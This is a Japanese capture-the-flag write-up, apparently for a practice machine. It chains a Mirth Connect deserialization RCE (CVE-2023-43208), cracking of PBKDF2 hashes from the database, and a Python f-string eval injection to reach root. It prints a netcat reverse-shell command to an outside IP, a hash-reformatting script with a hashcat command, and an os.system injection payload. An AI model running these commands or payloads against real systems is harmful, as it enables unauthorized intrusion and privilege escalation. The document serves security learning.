# Interpreter

| | |
|---|---|
| OS | Linux (Debian) |
| Difficulty | Medium |
| 攻略日 | 2026-07 |
| 主要テクニック | Mirth Connect RCE (CVE-2023-43208) / DB上のPBKDF2ハッシュのクラック / 内部Flaskサービスのf-string eval インジェクション (root) |

> 注記: 認証情報・ハッシュ・flagは伏せ、それらが写るスクショはflag部分を除いています。

## Recon

ポートは 22, 80, 443, 6661。Web は **Mirth Connect**（NextGen Healthcare の医療データ連携プラットフォーム）。

`/api/server/version` でバージョンを確認すると 4.4.0。

![](../img/Interpreter_01.png)

## Foothold

### Mirth Connect RCE (CVE-2023-43208)

Mirth Connect は Java の XStream デシリアライゼーションに起因する未認証RCE (CVE-2023-43208) を持つ。4.4.0 は対象。PoC は `/api/users` に悪意あるXMLをPOSTし、レスポンス500で実行成功を示す。

```
python3 CVE-2023-43208.py -c 'nc 10.10.16.4 123 -e /bin/sh' -u https://10.129.244.184 -p unix
```

![](../img/Interpreter_02.png)

nc で待ち受けると `mirth` ユーザ (uid=103) のシェルを取得。

> 補足: XStreamは信頼できないXMLをそのままオブジェクトに復元する設定だと、デシリアライズ時に任意コードを実行できる。バージョン特定→既知CVE照合が最短。

### DB認証情報 → ハッシュ取得

`/usr/local/mirthconnect/conf/mirth.properties` にDB認証情報 `mirthdb:<REDACTED>`。

MariaDB `mcbdd_prod` に接続し、`PERSON_PASSWORD` からハッシュ、`PERSON` からユーザ名 `sedric`（id=2, シェル持ち）を取得。

![](../img/Interpreter_06.png)

### ハッシュのクラック → sedric

Mirth のパスワードは PBKDF2-HMAC-SHA256。DBのbase64値を hashcat 形式に整形する（先頭8バイトがsalt、残りがダイジェスト）。

```python
import base64
raw = base64.b64decode(input())
salt, dk = raw[:8], raw[8:]
print(f"sha256:600000:{base64.b64encode(salt).decode()}:{base64.b64encode(dk).decode()}")
```

```
hashcat -m 10900 sedric_hashcat.txt rockyou.txt   # => sedric:<REDACTED>
```

得たパスワードで SSH ログイン → user.txt。

![](../img/Interpreter_10.png)

> 補足: mode 10900 は PBKDF2-HMAC-SHA256。独自保存形式でも、salt/反復回数/ダイジェストに分解して hashcat 形式へ整形すれば割れる。

## Privilege Escalation

### 内部サービスの発見

`127.0.0.1:54321` で root 権限の内部Flaskサービス `/usr/local/bin/notif.py` が動作。MirthConnectから渡される患者XMLを整形して通知ファイルに書き出すもの。核心は次の2行。

```python
template = f"Patient {first} {last} ({gender}), ... received from {sender} at {ts}"
return eval(f"f'''{template}'''")
```

ユーザ入力を含む `template` を f-string として `eval` している。

### f-string eval インジェクション → root

入力には `^[a-zA-Z0-9._'"(){}=+/]+$` のフィルタがあり、`-`（ハイフン）が使えない＝コマンド引数を直接渡せない。そこで、外側の `'''` を閉じて式を連結し、関数呼び出しを `eval` に評価させる。

```
<firstname>'''+str(os.system("/tmp/rev.sh"))+'''</firstname>
```

- `notif.py` 内で `os` がimport済みのため `os.system()` が使える
- 引数が渡せないので、リバースシェルは事前に `/tmp/rev.sh` として用意し、ファイル指定のみで実行
- `os.system` は実行結果を数値で返すため `str()` で連結してf-string評価エラーを回避

XMLペイロードを内部サービスへPOSTして発火させる。

![](../img/Interpreter_12.png)

root がサービスを実行しているため、root シェルを取得。

![](../img/Interpreter_11.png)

> 補足: `eval(f"f'''{template}'''")` は二重評価。入力で `'''` を閉じて `+式+` を差し込めば任意式が走る。入力フィルタで引数が使えない時は、ペイロードを事前ファイル化して「ファイル実行だけ」に落とす。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- 製品名（Mirth Connect）とバージョンが割れたら既知CVEへ直結。CVE-2023-43208 は未認証RCE。
- DBから得た独自形式のパスワードハッシュも、構造を理解して hashcat 形式に整形すれば割れる（PBKDF2 = mode 10900）。
- `eval`/`f-string` にユーザ入力が入る実装は危険。入力フィルタがあっても、使える文字だけで式を組み立てて評価させられることがある。
- 引数が渡せない制約は、ペイロードを事前にファイル化して回避する発想を持つ。
